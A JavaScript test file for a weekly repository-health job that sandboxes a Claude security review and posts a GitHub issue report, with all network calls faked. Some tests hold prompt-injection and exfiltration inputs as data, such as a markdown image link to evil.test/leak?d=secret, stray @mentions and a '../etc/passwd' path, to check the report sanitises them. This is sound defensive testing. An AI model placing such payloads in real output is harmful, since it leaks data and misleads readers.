// weekly-health.js (#203, #258): the weekly job a webapp project runs. No network and no Claude:
// every GitHub and registry read goes through a fake fetch, Claude through a fake runner. Tokens
// are made up here.
import { test } from "node:test";
import assert from "node:assert/strict";
import {
  CUT,
  isLogin,
  isNewer,
  knownFrom,
  pinsBehind,
  readAlerts,
  readPackages,
  reportText,
  runReport,
  runReview,
  runVisibility,
} from "./weekly-health.js";

const API = "https://api.github.test";
const REG = "https://registry.npmjs.org";
const REPO = "owner/name";
const SHA = "a".repeat(40);
const FAKE_GH = "gh-fake-token-made-up";
const FAKE_CLAUDE = "claude-fake-token-made-up";

/**
 * A fake fetch from a "METHOD url" → reply table; it records every call.
 * @param {Record<string, { status?: number, body: unknown, link?: string }>} routes
 */
function fakeFetch(routes) {
  /** @typedef {{ labels?: unknown, body?: string }} Sent */
  /** @type {{ url: string, method: string, body: Sent }[]} */
  const calls = [];
  /** @type {import("./weekly-health.js").FetchLike} */
  const fetch = async (url, init = {}) => {
    const method = init.method ?? "GET";
    /** @type {unknown} */
    const sent = init.body ? JSON.parse(init.body) : {};
    calls.push({ url, method, body: /** @type {Sent} */ (sent) });
    const r = routes[`${method} ${url}`];
    if (!r) throw new Error(`unexpected ${method} ${url}`);
    const status = r.status ?? 200;
    return {
      ok: status < 300,
      status,
      headers: { get: (/** @type {string} */ n) => (n === "link" ? (r.link ?? null) : null) },
      json: async () => r.body,
    };
  };
  return { fetch, calls };
}

const ALERTS = `${API}/repos/${REPO}/dependabot/alerts?state=open&per_page=100`;
const PAGE2 = `${ALERTS}&after=abc`;
const ISSUES = `${API}/repos/${REPO}/issues`;
const LIST = `${ISSUES}?state=open&labels=weekly-health&per_page=100`;
/** @param {string} s @param {number} n */
const sev = (s, n) => ({ number: n, security_vulnerability: { severity: s } });
/** @param {import("./weekly-health.js").FetchLike} fetch */
const gh = (fetch) => ({ api: API, repo: REPO, token: FAKE_GH, fetch });
const b64 = (/** @type {unknown} */ v) => Buffer.from(JSON.stringify(v)).toString("base64");
/** The review step output, read back. @param {string | undefined} s */
function unb64(s) {
  /** @type {unknown} */
  const v = JSON.parse(Buffer.from(s ?? "", "base64").toString("utf8"));
  return /** @type {import("./weekly-health.js").Review} */ (v);
}

/** The project files a fake checkout holds. */
const FILES = {
  "package.json": JSON.stringify({ dependencies: { "old-lib": "2.0.9" } }),
  "web/package.json": JSON.stringify({ devDependencies: { "@alpha/kit": "3.0.0" } }),
  "src/routes/delete.js": "export function deleteItem(req) { return db.run(req.query.id); }\n",
  "src/unread.js": "export const x = 1;\n",
  "README.md": "# alpha-app\n",
};

/**
 * Deps of one command with fakes; `env` adds to the GitHub env.
 * @param {{ routes?: Parameters<typeof fakeFetch>[0], env?: Record<string, string>, files?: Record<string, string>, claude?: (c: import("./weekly-health.js").ClaudeCall) => { code: number | null, stdout: string } }} o
 */
function deps({ routes = {}, env = {}, files = {}, claude }) {
  /** @type {Record<string, string>} */
  const all = { ...FILES, ...files };
  const { fetch, calls } = fakeFetch(routes);
  /** @type {Record<string, string>} */
  const outputs = {};
  /** @type {import("./weekly-health.js").ClaudeCall[]} */
  const claudeCalls = [];
  /** @type {import("./weekly-health.js").Deps} */
  const d = {
    env: {
      GITHUB_REPOSITORY: REPO,
      GITHUB_TOKEN: FAKE_GH,
      GITHUB_API_URL: API,
      GITHUB_SHA: SHA,
      ...env,
    },
    fetch,
    cwd: "/work/alpha-app",
    date: "2026-12-28",
    gitFiles: () => Object.keys(all),
    readFile: (rel) => {
      const t = all[rel];
      if (t === undefined) throw new Error(`no file ${rel}`);
      return t;
    },
    runClaude: async (c) => {
      claudeCalls.push(c);
      if (!claude) throw new Error("claude was not expected");
      return claude(c);
    },
    writeOutput: (name, value) => {
      outputs[name] = value;
    },
    makeTemp: () => "/tmp/weekly-health-empty",
  };
  return { d, calls, outputs, claudeCalls };
}

const PRIVATE = { [`GET ${API}/repos/${REPO}`]: { body: { private: true } } };
const QUIET = {
  ...PRIVATE,
  [`GET ${ALERTS}`]: { body: [] },
  [`GET ${REG}/old-lib/latest`]: { body: { version: "2.0.9" } },
  [`GET ${REG}/@alpha%2Fkit/latest`]: { body: { version: "3.0.0" } },
};

test("every page of alerts is read before counting: a critical alert on page 2 is counted", async () => {
  const { fetch } = fakeFetch({
    [`GET ${ALERTS}`]: { body: [sev("high", 1), sev("low", 2)], link: `<${PAGE2}>; rel="next"` },
    [`GET ${PAGE2}`]: { body: [sev("critical", 3)] },
  });
  const r = await readAlerts(gh(fetch));
  assert.deepEqual(r, {
    counts: { critical: 1, high: 1, medium: 0, low: 1 },
    total: 3,
    numbers: [1, 2, 3],
  });
});

test("only exact pins behind npm latest are listed, from every package.json in git", async () => {
  assert.equal(isNewer("1.2.3", "1.10.0"), true);
  assert.equal(isNewer("2.0.0", "1.9.9"), false);
  assert.equal(isNewer("1.0.0-rc.1", "1.0.0"), true);
  const { fetch, calls } = fakeFetch({
    [`GET ${REG}/old-lib/latest`]: { body: { version: "2.1.0" } },
    [`GET ${REG}/gone-lib/latest`]: { status: 404, body: {} },
    [`GET ${REG}/@alpha%2Fkit/latest`]: { body: { version: "3.0.1" } },
  });
  const pkg = {
    dependencies: { "old-lib": "2.0.9", "ranged-lib": "^1.0.0" },
    devDependencies: { "gone-lib": "1.0.0" },
  };
  assert.deepEqual(await pinsBehind(pkg, fetch), [
    { name: "gone-lib", pinned: "1.0.0", latest: null },
    { name: "old-lib", pinned: "2.0.9", latest: "2.1.0" },
  ]);
  assert.equal(calls.length, 2);
  const files = ["package.json", "web/package.json", "web/index.js"];
  const read = (/** @type {string} */ f) =>
    f === "package.json" ? '{"dependencies":{}}' : FILES["web/package.json"];
  assert.deepEqual(await readPackages(files, read, fetch), [
    { file: "package.json", behind: [] },
    {
      file: "web/package.json",
      behind: [{ name: "@alpha/kit", pinned: "3.0.0", latest: "3.0.1" }],
    },
  ]);
});

/** A stream-json run record: Read calls (one failed, one twice, one not code) then the result. */
function record(/** @type {Record<string, unknown>} */ result) {
  const read = (/** @type {string} */ id, /** @type {string} */ f) => ({
    type: "assistant",
    message: {
      content: [
        { type: "tool_use", id, name: "Read", input: { file_path: `/work/alpha-app/${f}` } },
      ],
    },
  });
  const done = (/** @type {string} */ id, err = false) => ({
    type: "user",
    message: { content: [{ type: "tool_result", tool_use_id: id, is_error: err }] },
  });
  return [
    read("1", "src/routes/delete.js"),
    done("1"),
    read("2", "src/routes/delete.js"),
    done("2"),
    read("3", "README.md"),
    done("3"),
    read("4", "src/unread.js"),
    done("4", true),
    { type: "result", subtype: "success", ...result },
  ]
    .map((l) => JSON.stringify(l))
    .join("\n");
}

test("review: Claude gets only PATH, HOME and its token, read-only flags, an empty folder; files opened are counted from the record", async () => {
  const finding = {
    severity: "high",
    kind: "injection",
    file: "src/routes/delete.js",
    function: "deleteItem",
    line: 1,
    title: "t",
    why: "w",
    fix: "f",
  };
  const { d, outputs, claudeCalls } = deps({
    env: {
      CLAUDE_CODE_OAUTH_TOKEN: FAKE_CLAUDE,
      PATH: "/usr/bin",
      HOME: "/home/runner",
      ACTIONS_RUNTIME_TOKEN: "x",
    },
    claude: () => ({
      code: 0,
      stdout: record({ is_error: false, structured_output: { findings: [finding] } }),
    }),
  });
  const r = await runReview(d);
  assert.equal(r.exit, 0);
  const call = claudeCalls[0];
  assert.ok(call);
  assert.deepEqual(call.env, {
    PATH: "/usr/bin",
    HOME: "/home/runner",
    CLAUDE_CODE_OAUTH_TOKEN: FAKE_CLAUDE,
  });
  assert.equal(call.cwd, "/tmp/weekly-health-empty");
  const flag = (/** @type {string} */ f) => call.args[call.args.indexOf(f) + 1];
  assert.equal(flag("--tools"), "Read,Grep,Glob");
  assert.equal(flag("--add-dir"), "/work/alpha-app");
  assert.equal(flag("--max-turns"), "200");
  const fixed =
    "--restricted --strict-mcp-config --disable-slash-commands --no-session-persistence";
  for (const f of fixed.split(" ")) assert.ok(call.args.includes(f), f);
  assert.match(String(flag("-p")), /in the folder \/work\/alpha-app for security holes/);
  const out = unb64(outputs.review);
  assert.deepEqual([out.ok, out.opened, out.codeFiles, out.findings.length], [true, 1, 2, 1]);
});

test("review: no token runs no Claude; a bad token is a failed part with Claude's words, cut", async () => {
  const none = deps({ env: { CLAUDE_CODE_OAUTH_TOKEN: "" } });
  const r1 = await runReview(none.d);
  assert.equal(r1.exit, 1);
  assert.equal(none.claudeCalls.length, 0);
  assert.match(r1.line, /no token/);
  const bad = deps({
    env: { CLAUDE_CODE_OAUTH_TOKEN: FAKE_CLAUDE },
    claude: () => ({
      code: 1,
      stdout: record({ is_error: true, result: `Failed to authenticate. ${"x".repeat(900)}` }),
    }),
  });
  const r2 = await runReview(bad.d);
  assert.equal(r2.exit, 1);
  const out = unb64(bad.outputs.review);
  assert.equal(out.ok, false);
  assert.match(out.reason, /^Failed to authenticate/);
  assert.equal(out.reason.length, CUT.reason);
});

test("visibility: a public repo is green with no review; an unreadable one is red", async () => {
  const pub = deps({ routes: { [`GET ${API}/repos/${REPO}`]: { body: { private: false } } } });
  assert.equal((await runVisibility(pub.d)).exit, 0);
  assert.equal(pub.outputs.private, "false");
  const no = deps({ routes: { [`GET ${API}/repos/${REPO}`]: { status: 404, body: {} } } });
  assert.equal((await runVisibility(no.d)).exit, 1);
  assert.equal(no.outputs.private, "false");
});

test("report: a public repo writes nothing and is green; an unreadable one writes nothing and is red", async () => {
  const pub = deps({ routes: { [`GET ${API}/repos/${REPO}`]: { body: { private: false } } } });
  assert.equal((await runReport(pub.d)).exit, 0);
  assert.deepEqual(
    pub.calls.map((c) => c.method),
    ["GET"],
  );
  const no = deps({ routes: { [`GET ${API}/repos/${REPO}`]: { status: 403, body: {} } } });
  assert.equal((await runReport(no.d)).exit, 1);
  assert.deepEqual(
    no.calls.map((c) => c.method),
    ["GET"],
  );
});

const EVIL = {
  severity: "critical",
  kind: "access",
  file: "src/routes/delete.js",
  function: "deleteItem",
  line: 1,
  title: "Delete with no login ``` ![x](https://evil.test/leak?d=secret) @someone",
  why: "w".repeat(2000),
  fix: "Add a login check.",
};
const OUTSIDE = {
  ...EVIL,
  kind: "secret",
  file: "../etc/passwd",
  function: "nothing",
  title: "outside",
};
const NO_FN = { ...EVIL, kind: "xss", function: "notInTheFile", title: "no fn" };
const NOT_IN_GIT = {
  ...EVIL,
  kind: "privacy",
  file: "src/missing.js",
  function: "",
  title: "gone",
};

/**
 * One report run on a project with no open report yet.
 * @param {Record<string, string>} env @param {Record<string, string>} [files]
 * @param {Parameters<typeof fakeFetch>[0]} [routes]
 */
async function firstReport(env, files = {}, routes = {}) {
  const x = deps({
    routes: {
      ...QUIET,
      [`GET ${LIST}`]: { body: [{ number: 12, pull_request: {} }] },
      [`POST ${ISSUES}`]: { body: { number: 9 } },
      [`POST ${ISSUES}/9/comments`]: { body: {} },
      [`PATCH ${ISSUES}/9`]: { body: { number: 9 } },
      ...routes,
    },
    env,
    files,
  });
  const r = await runReport(x.d);
  const writes = x.calls.filter((c) => c.method !== "GET");
  return { r, writes };
}

test("report: the first run makes a small issue, then one comment with counts and the link only, then the report", async () => {
  const findings = [EVIL, OUTSIDE, NO_FN, NOT_IN_GIT];
  const review = b64({ ok: true, reason: "", opened: 1, findings });
  const { r, writes } = await firstReport({ REVIEW: review, WEEKLY_HEALTH_OWNER: "alpha-owner" });
  assert.equal(r.exit, 0);
  assert.deepEqual(
    writes.map((c) => `${c.method} ${c.url.replace(API, "")}`),
    [
      `POST /repos/${REPO}/issues`,
      `POST /repos/${REPO}/issues/9/comments`,
      `PATCH /repos/${REPO}/issues/9`,
    ],
  );
  assert.deepEqual(writes[0]?.body.labels, ["weekly-health"]);
  assert.equal(
    writes[1]?.body.body,
    `@alpha-owner weekly health: new: 0 alerts, 0 old packages, 4 review findings. Report: https://github.com/${REPO}/issues/9`,
  );
  const body = String(writes[2]?.body.body);
  assert.match(body, /^Claude opened 1 of 2 code files\.$/m);
  // Claude's words only inside a code block, backticks gone, cut to a fixed length.
  const outside = body.replace(/```text\n[\s\S]*?\n```/g, "");
  assert.doesNotMatch(outside, /evil\.test|@someone|w{10}/);
  assert.match(body, /title: Delete with no login {2}!\[x\]\(https:\/\/evil\.test/);
  assert.match(body, new RegExp(`^why: w{${CUT.why}}$`, "m"));
  // Links only for files in git, built by the script; a function not in the file is dropped.
  const links = [...body.matchAll(/\]\((https:[^)]+)\)/g)].map((m) => m[1]);
  assert.deepEqual(
    links.filter((l) => !l?.includes("evil.test")),
    [
      `https://github.com/${REPO}/blob/${SHA}/src/routes/delete.js#L1`,
      `https://github.com/${REPO}/blob/${SHA}/src/routes/delete.js#L1`,
    ],
  );
  assert.match(body, /^file: \.\.\/etc\/passwd:1\nfunction: -$/m);
  assert.match(
    body,
    /^### 3\. critical · xss · \[open the file\][^\n]*\n\n```text\nfile: src\/routes\/delete\.js:1\nfunction: -$/m,
  );
  // A safe relative path that is not in git gets no link either.
  assert.match(body, /^### 4\. critical · privacy\n\n```text\nfile: src\/missing\.js:1$/m);
  assert.deepEqual(knownFrom(body).review.sort(), [
    "access:src/routes/delete.js:deleteItem",
    "privacy:src/missing.js:",
    "secret:../etc/passwd:",
    "xss:src/routes/delete.js:",
  ]);
});

test("report: text from the repo or GitHub (a file name, a package name, an alert message) stays inside a fence", async () => {
  const evil = "x\n\n```\n\n@someone ![x](https://evil.test/leak)\n\n";
  const name = `bad${evil}lib`;
  const { writes } = await firstReport(
    {
      REVIEW: b64({ ok: false, reason: evil, opened: 0, findings: [] }),
      WEEKLY_HEALTH_OWNER: "alpha-owner",
    },
    {
      [`docs\n\n@someone\n\n/package.json`]: "{}",
      "lib/package.json": JSON.stringify({ dependencies: { [name]: "1.0.0" } }),
    },
    {
      [`GET ${ALERTS}`]: { status: 403, body: { message: evil } },
      [`GET ${REG}/${name.replace("/", "%2F")}/latest`]: { status: 404, body: {} },
    },
  );
  const comment = String(writes[1]?.body.body);
  assert.equal((comment.match(/@/g) ?? []).length, 1);
  assert.match(comment, /^@alpha-owner weekly health: /);
  const body = String(writes[2]?.body.body);
  const outside = body.replace(/```text\n[\s\S]*?\n```/g, "");
  assert.doesNotMatch(outside, /@someone|evil\.test|```/);
  // Normal names still show, inside the fence.
  assert.match(body, /^package\.json: none, every exact pin is at npm latest\.$/m);
  assert.match(body, /^web\/package\.json: none, every exact pin is at npm latest\.$/m);
  assert.match(body, /^lib\/package\.json:\n {2}bad[^\n]*lib 1\.0\.0 -> could not read$/m);
});

test("report: the owner variable empty or not a plain login: said in the report, no mention, red", async () => {
  for (const owner of ["", "@alpha-owner", "alpha--owner", "-alpha", "a".repeat(40)])
    assert.equal(isLogin(owner), false, owner);
  assert.equal(isLogin("alpha-owner1"), true);
  const { r, writes } = await firstReport({
    REVIEW: b64({ ok: true, reason: "", opened: 0, findings: [] }),
    WEEKLY_HEALTH_OWNER: "@alpha-owner",
  });
  assert.equal(r.exit, 1);
  assert.doesNotMatch(String(writes[1]?.body.body), /@/);
  assert.match(
    String(writes[2]?.body.body),
    /WEEKLY_HEALTH_OWNER is empty or not a plain GitHub login/,
  );
});

/**
 * A later run on report #4 whose hidden list says what is known.
 * @param {{ known: unknown, routes?: Parameters<typeof fakeFetch>[0], review?: unknown }} o
 */
async function laterReport({ known, routes = {}, review }) {
  const old = `old report\n<!-- weekly-health-known ${b64(known)} -->\n`;
  const x = deps({
    routes: {
      ...QUIET,
      [`GET ${LIST}`]: {
        body: [
          { number: 7, body: "other" },
          { number: 4, body: old },
        ],
      },
      [`POST ${ISSUES}/4/comments`]: { body: {} },
      [`PATCH ${ISSUES}/4`]: { body: { number: 4 } },
      ...routes,
    },
    env: {
      REVIEW: b64(review ?? { ok: true, reason: "", opened: 1, findings: [EVIL] }),
      WEEKLY_HEALTH_OWNER: "alpha-owner",
    },
  });
  const r = await runReport(x.d);
  const writes = x.calls.filter((c) => c.method !== "GET");
  return { r, writes, body: String(writes.at(-1)?.body.body) };
}

const KNOWN_ALL = {
  alerts: [5],
  packages: ["old-lib"],
  review: ["access:src/routes/delete.js:deleteItem"],
};

test("report: nothing new sends no comment; a newer release of a listed package sends none either", async () => {
  const { r, writes } = await laterReport({
    known: KNOWN_ALL,
    routes: {
      [`GET ${ALERTS}`]: { body: [sev("high", 5)] },
      [`GET ${REG}/old-lib/latest`]: { body: { version: "2.2.0" } },
    },
  });
  assert.equal(r.exit, 0);
  assert.deepEqual(
    writes.map((c) => c.method),
    ["PATCH"],
  );
  assert.equal(writes[0]?.url, `${ISSUES}/4`);
});

test("report: alerts off is a failed part: the others still report, one comment names it, the run is red, old entries kept", async () => {
  const msg = "Dependabot alerts are disabled for this repository.";
  const { r, writes, body } = await laterReport({
    known: KNOWN_ALL,
    routes: { [`GET ${ALERTS}`]: { status: 403, body: { message: msg } } },
    review: { ok: false, reason: "Reached maximum number of turns (200)", opened: 0, findings: [] },
  });
  assert.equal(r.exit, 1);
  assert.match(String(writes[0]?.body.body), /Failed: alerts, review\. Report: /);
  assert.match(
    body,
    /^Dependabot alerts are off or cannot be read for this repo:\n```text\nHTTP 403: Dependabot alerts are disabled/m,
  );
  assert.match(
    body,
    /^## Security review\n\nFailed:\n```text\nReached maximum number of turns \(200\)\n```$/m,
  );
  assert.match(body, /^package\.json: none, every exact pin is at npm latest\.$/m);
  assert.deepEqual(knownFrom(body), { ...KNOWN_ALL, packages: [] });
});

test("report: a failed write gets one comment that says so, and the run is red", async () => {
  const { r, writes } = await laterReport({
    known: KNOWN_ALL,
    routes: {
      [`GET ${ALERTS}`]: { body: [sev("high", 5), sev("low", 6)] },
      [`PATCH ${ISSUES}/4`]: { status: 502, body: {} },
    },
  });
  assert.equal(r.exit, 1);
  assert.deepEqual(
    writes.map((c) => c.method),
    ["POST", "PATCH", "POST"],
  );
  assert.equal(writes[2]?.body.body, "Weekly health: writing the report failed (report HTTP 502).");
});

test("the report text: counts, pins per package.json, and 30 findings say the list is full", () => {
  const f = {
    severity: "low",
    kind: "other",
    file: "x",
    inGit: false,
    func: "",
    line: 0,
    title: "",
    why: "",
    fix: "",
  };
  const text = reportText({
    repo: REPO,
    sha: SHA,
    date: "2026-12-21",
    ownerOk: true,
    alerts: { counts: { critical: 1, high: 2, medium: 0, low: 0 }, total: 3, numbers: [1, 2, 3] },
    packages: [
      { file: "web/package.json", behind: [{ name: "old-lib", pinned: "2.0.9", latest: "2.1.0" }] },
    ],
    review: { ok: true, reason: "", opened: 31, codeFiles: 1277, findings: [] },
    findings: Array.from({ length: 30 }, () => f),
  });
  assert.match(text, /^Weekly health of owner\/name, 2026-12-21\./);
  assert.match(text, /^3 open: critical 1, high 2, medium 0, low 0\.$/m);
  assert.match(text, /^```text\nweb\/package\.json:\n {2}old-lib 2\.0\.9 -> 2\.1\.0\n```$/m);
  assert.match(text, /^Claude opened 31 of 1277 code files\.\nThe list is full/m);
});
